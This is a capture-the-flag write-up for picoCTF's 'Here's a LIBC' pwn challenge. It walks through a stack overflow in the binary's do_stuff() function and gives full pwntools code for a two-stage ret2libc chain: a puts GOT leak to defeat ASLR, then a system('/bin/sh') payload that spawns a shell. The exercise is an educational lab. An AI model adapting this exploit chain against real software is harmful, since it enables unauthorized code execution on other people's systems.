---
title: "Here's a LIBC"
date: 2026-12-22
platform: "picoCTF"
category: "pwn"
difficulty: "Hard"
points: 90
arch: "x86-64"
format: "ELF"
time: "2 hr"
minutes: 120
tags: ["ret2libc", "puts leak", "system", "ASLR"]
class: ["ROP", "Leaks & ASLR"]
---
`file vuln`
![screenshot](/img/crackmes/heres-a-libc/e25addc54ec17be9c33974a9137a2018.png)

`file libc.so.6`
![screenshot](/img/crackmes/heres-a-libc/dddee29135e8a5862331156318373081.png)

`checksec vuln`
![screenshot](/img/crackmes/heres-a-libc/bfe9a422d4ac8d69f222b5c914251614.png)

Ran `pwninit --bin vuln --libc libc.so.6`, which produced `vuln_patched` and `ld-2.27.so`. Running `vuln_patched`:

![screenshot](/img/crackmes/heres-a-libc/ae20b388e387664ad03e4458847f78ab.png)

The program capitalizes every odd letter of our input:
![screenshot](/img/crackmes/heres-a-libc/6d161df3e181f5d080feee2d4a91adaa.png)

![screenshot](/img/crackmes/heres-a-libc/38b47e7efeb1c92611f450d623ae6636.png)

Past the 99th letter it stops capitalizing, and it crashes at offset 136:
![screenshot](/img/crackmes/heres-a-libc/5fb388effed5afdfbaf1310e9c86e83e.png)

Ghidra analysis shows no path in the program prints `flag.txt`, so this challenge is about popping a shell instead.

To pop a shell we need `system` and the string `/bin/sh`. Find the string first:

```bash
strings -a -t x libc.so.6 | grep /bin/sh   # -t x prints the hex offset
```

![screenshot](/img/crackmes/heres-a-libc/988fe357544a6eb075cd866972c03c45.png)

`/bin/sh` is in libc at offset `0x1b40fa`.

Now `system` and `puts`: `system` executes `/bin/sh`, and `puts` leaks its own live address so we can find libc's base.

```bash
readelf -s libc.so.6 | grep ' puts@'
readelf -s libc.so.6 | grep ' system@'
```

![screenshot](/img/crackmes/heres-a-libc/5771255f48c8b4308b5a59e200046cf3.png)

`puts` is at offset `0x80a30`, `system` at `0x4f4e0`.

The program also prints a single `d` after a certain amount of input:
![screenshot](/img/crackmes/heres-a-libc/ae3138f04f4e98a93b2c9bfe9bdadba3.png)

In Ghidra, the vuln is in `do_stuff()`: it only converts the first 100 bytes of input, but the buffer holds 112:

![screenshot](/img/crackmes/heres-a-libc/38fdded76e5c63cf789dbc38e58bdcff.png)

So the last 12 bytes we can write freely, unchanged by the case-conversion:

![screenshot](/img/crackmes/heres-a-libc/b43be60873e780e3a22d63e9f39d20c7.png)

Here are the last 12 bytes not being converted, and I found the exact offset in pwndbg via `cyclic`:

![screenshot](/img/crackmes/heres-a-libc/6a450d8eefc98232049edb554952322f.png)

Now let's build the payload:

1. puts = 0x80a30 -> `libc_base = leak - 0x80a30`
2. system = 0x4f4e0 -> `system_addr = libc_base + 0x4f4e0`
3. `/bin/sh` = `0x1b40fa`

```python
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/hereLibc/vuln_patched')
context.log_level = 'debug'
p = process(elf.path, cwd='/home/sin/Downloads/hereLibc')
rop = ROP(elf)

#Offset
offset = b'A' * 136

#ROP essentials
pop_rdi=rop.find_gadget(['pop rdi'])[0]
ret = rop.find_gadget(['ret'])[0]

#Find and Jump
putsPLT = elf.plt['puts']
putsGOT = elf.got['puts']
```

First we leak an address, take it in, find the base, then add the offsets to reach `/bin/sh` and `system`.

First payload:

```python
payload1 = offset + p64(pop_rdi) + p64(putsGOT) + p64(putsPLT) + p64(elf.sym['do_stuff'])
```

Why `do_stuff`? We need a second input. A bare `ret` would just exit the program, whereas returning into `do_stuff()` runs the read again and gives us round two.

Payload and send:

```python
payload1 = offset + p64(pop_rdi) + p64(putsGOT) + p64(putsPLT) + p64(elf.sym['do_stuff'])

p.recvuntil(b'EcHo sErVeR!\n')
p.sendline(payload1)
p.recvline()
leak = p.recv(6)                 # exactly 6 bytes, don't let \n split it
leak = u64(leak.ljust(8, b'\x00'))
```

Catching the leak tripped me up: the leaked address had a newline byte in it all along, so `recvline` split it and I was only reading the `0x30`, one byte of the address. Reading a fixed amount with `recv(6)` gets the full leak instead.

Then the address math:

```python
libc_base = leak - 0x80a30
system = libc_base + 0x4f4e0
binsh = libc_base + 0x1b40fa
```

`do_stuff` returned and is waiting for input again, so send a second payload to get the shell:

```python
payload2 = offset + p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system)
p.sendline(payload2)
p.interactive()
```

And here it is in action:
![screenshot](/img/crackmes/heres-a-libc/cbb74cd1da4ea233b1c0a4805154c8ef.png)
